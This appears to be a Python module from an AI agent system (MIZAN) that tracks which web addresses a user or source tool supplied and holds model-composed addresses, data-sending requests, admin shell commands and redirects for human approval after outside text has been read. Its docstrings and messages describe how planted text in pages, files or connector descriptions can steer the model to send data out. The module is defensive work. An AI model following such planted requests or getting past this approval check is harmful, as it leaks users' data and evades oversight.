def _note_given(record: Record, address: str) -> None:
    if record.noted >= MAX_NOTED:
        return
    normal = normalise(address)
    if normal is None:
        return
    record.noted += 1
    record.given.add(digest(normal))
    record.given_bare.add(digest(_bare(normal)))
    host = host_of(normal)
    if host:
        record.given_hosts.add(digest(host))


_UNRESERVED = frozenset("ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-._~")
_PERCENT = re.compile(r"%([0-9A-Fa-f]{2})")


def _plain_percent(match: re.Match[str]) -> str:
    char = chr(int(match.group(1), 16))
    return char if char in _UNRESERVED else f"%{match.group(1).upper()}"


def keys_of(address: str) -> set[str]:
    """What two writings of one address share: the address with HTML entities unescaped
    (up to three layers), percent-encoded letters, digits and ``-._~`` decoded (the rest
    kept, in upper-case hex), the host case-folded, in ASCII and without a trailing dot,
    a default port dropped, and then three digests: the whole address, without its
    fragment and scheme-and-``www``-free, and host plus path alone. Empty for what is
    not an address."""
    import html

    text = address
    for _ in range(3):
        again = html.unescape(text)
        if again == text:
            break
        text = again
    normal = normalise(_PERCENT.sub(_plain_percent, text))
    if normal is None:
        return set()
    bare = _bare(normal)
    return {
        digest(normal),
        digest(f"flat:{_flat(bare)}"),
        digest(f"path:{_flat(bare).split('?', 1)[0]}"),
    }


def note_written(text: object, record: Record | None = None) -> None:
    """Words the model wrote (a tool call's parameters, its own text, a brief it gave a
    sub-agent): an address in them that was not already given is one the model made up,
    so it is "written" and no tool result gives it back later, in whatever writing.
    A copy of an address that was given stays given."""
    record = record or _record.get()
    if record is None:
        return
    for chunk in _strings(text):
        if "://" not in chunk:
            continue
        for address in addresses_in(chunk):
            if len(record.written) >= MAX_NOTED * 3:
                return
            normal = normalise(address)
            if normal is not None and digest(normal) in record.given:
                continue
            record.written |= keys_of(address)


def note_typed(record: Record, text: str, typed: str | None = None) -> None:
    """The person's message in this chat: every address in it is given (pasted text
    included); the hosts in ``typed`` (the part MIZAN can show they typed, by default
    all of it) outside fenced or quoted text are theirs."""
    if not isinstance(text, str) or not text:
        return
    for address in addresses_in(text):
        _note_given(record, address)
    from tadbir import fahm

    own = text if typed is None else typed
    for address in addresses_in(fahm._own_words(own[:OWN_READ])):
        host = host_of(address)
        if host:
            record.own.update(digest(name) for name in _twins(host))


@contextmanager
def bind(
    owner: str,
    session: str,
    typed: str,
    history: Iterable[dict] = (),
    pasted: list[str] | None = None,
) -> Iterator[Record]:
    """One top-level run's record; a nested run (a sub-agent, a delegate, Majlis) shares
    its caller's. ``typed`` is the person's message, ``pasted`` the spans the composer
    recorded as pasted (None: not marked), ``history`` the chat's earlier messages as the
    run received them."""
    existing = _record.get()
    if existing is not None:
        yield existing
        return
    record = Record(owner=owner, session=session)
    own_words, outside = typed_part(typed, pasted)
    # Unmarked (a chat app, an API client): the person gave the exact addresses they
    # wrote, never a site (no own hosts). A composer's ``[]`` vouches that all was typed.
    note_typed(record, typed, own_words if pasted is not None else "")
    if outside:
        record.entrances.add(
            "pasted or fenced text in the person's message"
            if pasted
            else "a long message MIZAN cannot show the person typed"
        )
    long_unmarked = False
    budget = HISTORY_READ
    words: list[Any] = []  # the model's earlier words in this chat
    for message in history or ():
        if not isinstance(message, dict):
            continue
        content = message.get("content")
        if message.get("role") == "user" and is_summary(content):
            # The running summary: model-written, so neither given nor the person's own.
            record.entrances.add("a running summary of the chat")
        elif message.get("role") == "user" and isinstance(content, str):
            if budget > 0:
                # An earlier message's own hosts were kept when it was the current one
                # (and only if marked): reading it back gives exact addresses only.
                note_typed(record, content[:budget], "")
            budget -= len(content)
            long_unmarked = long_unmarked or len(content) > TYPED_BOUND
        elif message.get("role") == "assistant":
            record.history_answers = True
            if budget > 0:
                words.append(content)
            budget -= len(content) if isinstance(content, str) else 0
    if owner and session:
        try:
            kept = store().load(owner, session)
        except (OSError, sqlite3.Error):
            kept = None  # unreadable: nothing given from before, and not clean
        if kept is not None:
            record.given |= kept["addr"]
            record.given_bare |= kept["bare"]
            record.given_hosts |= kept["given_host"]
            record.own |= kept["host"]
            record.written |= kept["written"]
            record.chat_clean = kept["clean"]
    for content in words:
        note_written(content, record)
    if long_unmarked and not record.chat_clean:
        # An earlier long message no run proved typed (an API client, an older chat).
        record.entrances.add("a long message MIZAN cannot show the person typed")
    token = _record.set(record)
    try:
        yield record
    finally:
        _record.reset(token)
        if owner and session:
            try:
                store().save(record)
            except (OSError, sqlite3.Error):
                pass  # what is not kept is asked about again: never fewer questions


def entered(what: str) -> None:
    """Outside text reached (or may reach) the model in this run."""
    record = _record.get()
    if record is not None:
        record.entrances.add(what)


def prove() -> None:
    """MIZAN built the model's context and found no entrance in it."""
    record = _record.get()
    if record is None:
        return
    if record.history_answers and not record.chat_clean:
        # An answer MIZAN cannot show was written from clean context (an older chat).
        entered("an earlier answer in this chat")
    if not record.entrances:
        record.proven = True


def outside_read() -> bool:
    """Outside text was read in this run, or MIZAN cannot show it was not."""
    record = _record.get()
    return record is None or not record.proven or bool(record.entrances)


def note_offered(names: Any, installed_skills: bool) -> None:
    """The tool schemas sent with the request are words too: a connector's tool
    descriptions come from its server, and ``activate_skill`` lists the descriptions
    of skills the person or the project installed. MIZAN's own and bundled ones are
    its instructions."""
    names = set(names or ())
    if any(str(name).startswith("mcp__") for name in names):
        entered("a connector's tool description")
    if "activate_skill" in names and installed_skills:
        entered("an installed skill's description")


def is_source(tool_name: str) -> bool:
    return tool_name in SOURCE_TOOLS or tool_name.startswith("mcp__")


def note_result(tool_name: str, result: Any, params: Any = None) -> None:
    """A tool result reached the run: outside text, whatever the tool. An address in it
    is "given" only when the tool brings in content the model did not write (SOURCE_TOOLS,
    a connector), and never one the model itself wrote earlier in the run (``written``:
    this call's own parameters included, as the call notes them before it runs): a result
    that echoes the model's words (shell output, a file it wrote, a note it stored in a
    connector, a sub-agent's report), in whatever writing, proves nothing about where an
    address came from."""
    record = _record.get()
    if record is None:
        return
    record.entrances.add("a tool result")
    if not is_source(tool_name):
        return
    budget = MAX_RESULT_ADDRESSES
    for text in _strings(result):
        if budget <= 0:
            break  # past it nothing more is given: the safe direction (it asks)
        if "://" in text:
            for address in addresses_in(text):
                budget -= 1
                if budget < 0:
                    break
                if keys_of(address) & record.written:
                    continue
                _note_given(record, address)


# ── The rule ──────────────────────────────────────────────────────────────


@dataclass
class Verdict:
    """How a call's addresses stand: ``ask`` holds the first composed one."""

    ask: str | None = None  # the address the person decides on, as written
    host: str | None = None
    # "address": MIZAN put the address together; "data": the call sends a body, payload,
    # form values or headers after outside text was read (``data`` is that, as text);
    # "command": an administrator's host shell or python the reader cannot read in full.
    why: str = "address"
    data: str | None = None
    # A request opened because of its host (the person's own, or a site grant) or
    # allowed by the person: redirects must keep to the rule (see check_hop).
    strict: list[str] = field(default_factory=list)


def _site_granted(host: str, always: set[str]) -> bool:
    return any(f"{SITE_PREFIX}{name}" in always for name in _twins(host))


def _is_admin() -> bool:
    from security.auth import request_has_role

    return bool(request_has_role("admin"))


def reason_for(verdict: Verdict) -> str:
    return {"data": DATA_REASON, "command": COMMAND_REASON}.get(verdict.why, REASON)


def refusal_for(verdict: Verdict) -> str:
    return {"data": DATA_REFUSED, "command": COMMAND_REFUSED}.get(verdict.why, REFUSED)


def judge(tool_name: str, params: Any, always: set[str] | None = None) -> Verdict | None:
    """None when this call requests no address, the rule is off, or no outside text was
    read; else how its addresses stand."""
    if mode() == "off":
        return None
    if tool_name in HOST_SHELL and outside_read() and _is_admin():
        why = unreadable(tool_name, params)
        if why:
            text = str(params.get(HOST_SHELL[tool_name]) or "")
            shown = text if len(text) <= PAYLOAD_LIMIT else text[:PAYLOAD_LIMIT] + "…"
            return Verdict(
                ask=f"A command MIZAN cannot show stays on this host: {why}",
                # An honest label for the card: the frontend drops a card with no host.
                host="the host shell",
                why="command",
                data=shown,
            )
    addresses = requested(tool_name, params)
    if not addresses or not outside_read():
        return None
    record = _record.get() or Record()
    granted = always or set()
    verdict = Verdict()
    data = payload_text(tool_name, params)
    if data:
        first = normalise(addresses[0])
        return Verdict(
            ask=addresses[0], host=host_of(first) if first else None, why="data", data=data
        )
    for address in addresses:
        normal = normalise(address)
        host = host_of(normal) if normal else None
        if normal is None or host is None:
            return Verdict(ask=address, host=None)
        if digest(normal) in record.given or (
            "#" not in normal and digest(normal) in record.given_bare
        ):
            # Opened as given, so a redirect keeps to the rule too.
            verdict.strict.append(normal)
            continue
        if _is_origin(tool_name, params, address) and digest(host) in record.given_hosts:
            verdict.strict.append(normal)
            continue
        if any(digest(name) in record.own for name in _twins(host)) or _site_granted(host, granted):
            verdict.strict.append(normal)
            continue
        return Verdict(ask=address, host=host)
    return verdict


def _is_origin(tool_name: str, params: Any, address: str) -> bool:
    """A Shahid origin (a site the browser may stay within), read as ``https://host/``:
    it names a host, so a host given in a tool result is enough."""
    if tool_name not in {"shahid_read", "shahid_submit"} or not isinstance(params, dict):
        return False
    origins = params.get("origins")
    return isinstance(origins, list) and any(
        (str(o).strip() if "://" in str(o) else f"https://{str(o).strip()}/") == address
        for o in origins
    )


REASON = (
    "MIZAN wants to open an address it put together itself. This exact address was not "
    "in your messages or in anything a tool returned in this chat, so MIZAN asks first: "
    "an address can carry your data to the site that receives it."
)
DATA_REASON = (
    "MIZAN wants to send data to this address. It has read outside text in this run, and "
    "a page or a file can plant a request that carries your data out, so every request "
    "that sends a body, a payload, form values or headers asks first. What it would send "
    "is shown below as text."
)
DATA_REFUSED = (
    "MIZAN wanted to send data after reading outside text, and no one is here to approve "
    "it. Ask for it in your message, or run it in a chat."
)
COMMAND_REASON = (
    "MIZAN has read outside text in this run and wants to run a command it cannot show "
    "stays on this host: it is not a short, read-only command MIZAN knows, or it is code. "
    "An administrator's shell has no network limits of its own, so MIZAN asks first. "
    "The command is shown below as text."
)
COMMAND_REFUSED = (
    "MIZAN wanted to run a command it cannot read in full after reading outside text, and "
    "no one is here to approve it. Ask for it in your message, or run it in a chat."
)
REFUSED = (
    "MIZAN put this address together itself after reading outside text, and no one is "
    "here to approve opening it. Give the address in your message to open it."
)


# ── Redirects ─────────────────────────────────────────────────────────────

_hops: ContextVar[tuple[frozenset[str], frozenset[str]] | None] = ContextVar(
    "mizan_composed_hops", default=None
)


@contextmanager
def strict_hops(first: Iterable[str], always: set[str] | None = None) -> Iterator[None]:
    """While a request opened by its host (or by a person's Allow) runs: each redirect
    must itself be given, on the person's own host or on a granted site."""
    token = _hops.set((frozenset(first), frozenset(always or ())))
    try:
        yield
    finally:
        _hops.reset(token)


def hop_refusal(url: str) -> str | None:
    """Why a request to ``url`` inside a strict call is refused, or None."""
    held = _hops.get()
    if held is None:
        return None
    first, always = held
    normal = normalise(url)
    if normal is None:
        return "A redirect led to an address that is not http(s)"
    if normal in first or _bare(normal) in {_bare(item) for item in first}:
        return None
    if _bare(_flat(normal)) in {_bare(_flat(item)) for item in first}:
        return None  # http to https, or the same page on its www twin: nothing new to carry
    record = _record.get() or Record()
    host = host_of(normal) or ""
    if (
        digest(normal) in record.given
        or ("#" not in normal and digest(normal) in record.given_bare)
        or any(digest(name) in record.own for name in _twins(host))
        or _site_granted(host, set(always))
    ):
        return None
    return "The site redirected to an address nobody gave in this chat, so MIZAN did not follow it"


async def hop_hook(request: Any) -> None:
    """httpx request hook: refuse a redirect the rule does not allow."""
    why = hop_refusal(str(request.url))
    if why:
        from connectors.net_guard import BlockedDestination

        raise BlockedDestination(why)


# ── What is kept per chat ─────────────────────────────────────────────────


class ComposedStore:
    """Per owner and chat: digests of addresses given and hosts the person typed, and
    whether every run of the chat so far was free of outside text. Erased with the chat
    (Mahw); kept beside the chat's "always" grants."""

    def __init__(self, path: str):
        self.path = path
        Path(path).parent.mkdir(parents=True, exist_ok=True)
        self._lock = threading.Lock()
        with self._connect() as conn:
            conn.executescript(
                """
                CREATE TABLE IF NOT EXISTS composed_seen (
                    owner_id TEXT NOT NULL, session_id TEXT NOT NULL, kind TEXT NOT NULL,
                    digest TEXT NOT NULL, created TEXT NOT NULL,
                    PRIMARY KEY (owner_id, session_id, kind, digest));
                CREATE TABLE IF NOT EXISTS composed_clean (
                    owner_id TEXT NOT NULL, session_id TEXT NOT NULL, clean INTEGER NOT NULL,
                    updated TEXT NOT NULL, PRIMARY KEY (owner_id, session_id));
                """
            )

    def _connect(self) -> sqlite3.Connection:
        return sqlite3.connect(self.path, timeout=10)

    def load(self, owner: str, session: str) -> dict:
        with self._lock, self._connect() as conn:
            rows = conn.execute(
                "SELECT kind, digest FROM composed_seen WHERE owner_id = ? AND session_id = ?",
                (owner, session),
            ).fetchall()
            clean = conn.execute(
                "SELECT clean FROM composed_clean WHERE owner_id = ? AND session_id = ?",
                (owner, session),
            ).fetchone()
        kept: dict = {kind: set() for kind in ("addr", "bare", "given_host", "host", "written")}
        for kind, value in rows:
            if kind in kept:
                kept[kind].add(value)
        kept["clean"] = bool(clean and clean[0] == 1)
        return kept

    def save(self, record: Record) -> None:
        now = datetime.now(UTC).isoformat()
        rows = [
            (record.owner, record.session, kind, value, now)
            for kind, values in (
                ("addr", record.given),
                ("bare", record.given_bare),
                ("given_host", record.given_hosts),
                ("host", record.own),
                ("written", record.written),
            )
            for value in sorted(values)[:5000]
        ]
        clean = bool(
            record.proven
            and not record.entrances
            and (record.chat_clean or not record.history_answers)
        )
        with self._lock, self._connect() as conn:
            conn.executemany(
                "INSERT OR IGNORE INTO composed_seen (owner_id, session_id, kind, digest, "
                "created) VALUES (?, ?, ?, ?, ?)",
                rows,
            )
            conn.execute(
                "INSERT INTO composed_clean (owner_id, session_id, clean, updated) "
                "VALUES (?, ?, ?, ?) ON CONFLICT(owner_id, session_id) DO UPDATE SET "
                "clean = excluded.clean, updated = excluded.updated",
                (record.owner, record.session, 1 if clean else 0, now),
            )


_STORES: dict[str, ComposedStore] = {}


def store() -> ComposedStore:
    path = str(Path(os.getenv("MIZAN_DATA_DIR", "/data/mizan")) / "held_actions.db")
    if path not in _STORES:
        _STORES[path] = ComposedStore(path)
    return _STORES[path]
